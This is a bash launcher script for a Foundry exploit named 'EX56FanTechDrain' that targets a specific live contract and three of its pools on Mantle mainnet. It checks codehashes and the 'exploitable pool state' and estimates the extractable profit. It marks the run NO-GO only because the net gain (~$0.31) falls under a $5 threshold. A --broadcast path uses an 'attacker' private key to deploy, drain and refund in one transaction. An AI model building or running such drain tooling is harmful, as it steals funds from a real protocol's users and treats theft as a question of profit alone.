#!/usr/bin/env bash
# EX-56 guarded launcher: preflight + dry-run default + chain-id check + confirm gates.
# VERDICT NO-GO (net after exit ~$0.31, far below $5). Package is complete but do not broadcast.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
if [[ "$MODE" != "--dry-run" && "$MODE" != "--broadcast" ]]; then
  echo "Usage: $0 [--dry-run|--broadcast]" >&2
  exit 2
fi

FT="0x53167401aeebFf5677C31E1DDA945628422D7Ed2"
IMPL="0x20aa28a1f66a6cbd97de8eb1907a5643eef7a108"
P1="0xd1ECf659e88d0195Dc59B5F888aFa375394642f4"
P2="0x21A9fD1AE8FdC6ac2b794ecb35A8a7D618DEEC38"
P3="0x4B4B306A8a7FFDdaa1808e462f220702c67b8DD6"
EXPECTED_PROXY_HASH="0x4d9be648c5bf39973670d9f8b481d5d0b971e6a2db2deccc6b98cde21c5dd83e"
EXPECTED_IMPL_HASH="0x16bc16a86b92048746ce3c281e8c260eebcd63fc08c2734ccf843bec5b68e18a"

: "${RPC_URL:?set RPC_URL to a Mantle mainnet read RPC (e.g. https://rpc.mantle.xyz)}"
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-https://rpc.mantle.xyz}"
BLOCK_NUMBER="${BLOCK_NUMBER:-0}"

chain_id=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$chain_id" != "5000" ]]; then
  echo "ABORT: RPC_URL chain id=$chain_id, expected 5000 (Mantle)" >&2
  exit 1
fi
block=$(cast block-number --rpc-url "$RPC_URL")

ph=$(cast keccak "$(cast code "$FT" --rpc-url "$RPC_URL")")
ih=$(cast keccak "$(cast code "$IMPL" --rpc-url "$RPC_URL")")
if [[ "$ph" != "$EXPECTED_PROXY_HASH" || "$ih" != "$EXPECTED_IMPL_HASH" ]]; then
  echo "ABORT: codehash mismatch proxy=$ph impl=$ih" >&2
  exit 1
fi

IMPL_SLOT=$(cast storage "$FT" 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc --rpc-url "$RPC_URL")
if [[ "${IMPL_SLOT: -40}" != "${IMPL:2}" ]]; then
  echo "ABORT: EIP-1967 implementation slot=$IMPL_SLOT expected $IMPL" >&2
  exit 1
fi

BAL=$(cast balance "$FT" --rpc-url "$RPC_URL")
S1=$(cast call "$FT" "supplyOf(address)(uint256)" "$P1" --rpc-url "$RPC_URL" | awk '{print $1}')
V1=$(cast call "$FT" "getPoolValue(address)(uint256)" "$P1" --rpc-url "$RPC_URL" | awk '{print $1}')
S2=$(cast call "$FT" "supplyOf(address)(uint256)" "$P2" --rpc-url "$RPC_URL" | awk '{print $1}')
V2=$(cast call "$FT" "getPoolValue(address)(uint256)" "$P2" --rpc-url "$RPC_URL" | awk '{print $1}')
S3=$(cast call "$FT" "supplyOf(address)(uint256)" "$P3" --rpc-url "$RPC_URL" | awk '{print $1}')
V3=$(cast call "$FT" "getPoolValue(address)(uint256)" "$P3" --rpc-url "$RPC_URL" | awk '{print $1}')
if [[ "$S1" != "2" || "$V1" != "994911782935272739" || "$S2" != "2" || "$V2" != "988974965981579548" || "$S3" != "2" || "$V3" != "2526341626595034275" ]]; then
  echo "ABORT: exploitable pool state changed S/V=($S1,$V1) ($S2,$V2) ($S3,$V3)" >&2
  exit 1
fi

echo "EX-56 preflight"
echo "  chain_id=5000 block=$block"
echo "  FT=$FT proxy_codehash=$ph impl=$IMPL codehash=$ih balance_wei=$BAL"
echo "  P1=$P1 supply=$S1 value=$V1"
echo "  P2=$P2 supply=$S2 value=$V2"
echo "  P3=$P3 supply=$S3 value=$V3"
echo "  gross extractable=1.805405537960697912 MNT (~\$0.3455 at MNT \$0.191396); gas ~0.0479 MNT; net after exit ~\$0.31"
echo "  NO-GO: net < \$5 threshold; one-shot; full exit costs 7.9% via Relay."

if [[ "$MODE" == "--dry-run" ]]; then
  echo "  mode=DRY_RUN (no broadcast; no PRIVATE_KEY needed)."
  RPC_URL="$RPC_URL" DRY_RUN=1 BLOCK_NUMBER="$BLOCK_NUMBER" \
    forge script script/EX56FanTechDrain.s.sol:EX56FanTechDrain -vvv
  echo "DRY-RUN complete. No transaction broadcast. Remove out/ and cache/ after local compilation."
  exit 0
fi

# Broadcast gates
: "${PRIVATE_KEY:?set PRIVATE_KEY for --broadcast (never commit or paste it)}"
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND" ]]; then
  echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND to broadcast" >&2
  exit 1
fi
if [[ "${ACKNOWLEDGE_NO_GO:-}" != "YES_I_UNDERSTAND_PROFIT_BELOW_5USD" ]]; then
  echo "ABORT: NO-GO (net ~\$0.31 < \$5). Set ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_PROFIT_BELOW_5USD AND CONFIRM_BROADCAST=YES_I_UNDERSTAND to override (NOT RECOMMENDED)." >&2
  exit 1
fi
bcast_chain=$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")
if [[ "$bcast_chain" != "5000" ]]; then
  echo "ABORT: BROADCAST_RPC_URL chain id=$bcast_chain expected 5000" >&2
  exit 1
fi
ATTACKER=$(cast wallet address --private-key "$PRIVATE_KEY")
MNT_BAL=$(cast balance "$ATTACKER" --rpc-url "$RPC_URL")
if (( MNT_BAL < 9100000000000000000 )); then
  echo "ABORT: attacker $ATTACKER MNT balance=$MNT_BAL < 9.1 MNT (9.02 working + gas buffer)" >&2
  exit 1
fi
echo "  broadcast_rpc=$BROADCAST_RPC_URL (Mantle sequencer; no public mempool)"
echo "  attacker=$ATTACKER MNT=$MNT_BAL"
echo "  Broadcasting single atomic constructor tx (FanTechDrain deploy+drain+refund) via Mantle sequencer."
DRY_RUN=0 RPC_URL="$RPC_URL" \
  forge script script/EX56FanTechDrain.s.sol:EX56FanTechDrain \
  --rpc-url "$BROADCAST_RPC_URL" --broadcast --slow -vvv
echo "BROADCAST complete. If successful, constructor refunds 9.02 MNT budget + ~1.805 MNT profit to attacker in one tx; remove out/ and cache/."
